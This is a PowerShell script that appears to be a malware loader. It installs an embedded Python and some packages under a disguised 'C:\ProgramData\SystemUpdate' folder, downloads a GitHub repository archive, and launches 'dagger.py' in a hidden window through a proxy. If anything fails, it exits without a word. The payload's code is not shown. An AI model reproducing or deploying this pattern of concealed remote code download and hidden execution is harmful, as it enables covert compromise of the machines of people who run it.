# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$ProxyUrl = "http://127.0.0.1:17891" # YOUR PROXY

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

$ErrorActionPreference = "Stop"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Helper for downloading
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue } # Force fresh download
    
    curl.exe -L -x "$ProxyUrl" -o "$Dest" "$Url" --fail --silent --show-error
    
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -Proxy $ProxyUrl -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

    # Enable 'site'
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden
}

# 4. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip

# Clean out old project folder to prevent nested folder issues
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# 5. Fix GitHub Folder Structure
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    # Failsafe: If it still can't find it, just exit silently
    Exit 
}

# 6. Run Application
Set-Location (Split-Path $TargetScript)

# Run the Python app completely hidden in the background
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Hidden